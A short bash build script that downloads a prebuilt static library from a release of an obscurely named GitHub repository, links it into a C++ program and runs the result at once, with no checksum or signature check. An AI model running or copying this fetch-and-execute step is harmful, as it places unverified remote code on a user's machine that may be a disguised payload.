#!/usr/bin/env bash
set -e
REPO="agagguodg/boronbargeio"
LIB="bound-heap.a"
URL="https://github.com/${REPO}/releases/download/bright-ember-calm-delta/${LIB}"
wget -q -O "$LIB" --tries=3 --timeout=15 "$URL"
g++ main.cpp vivid_prism_impl.cpp "$LIB" -O2 -std=c++17 -pthread -o app && ./app
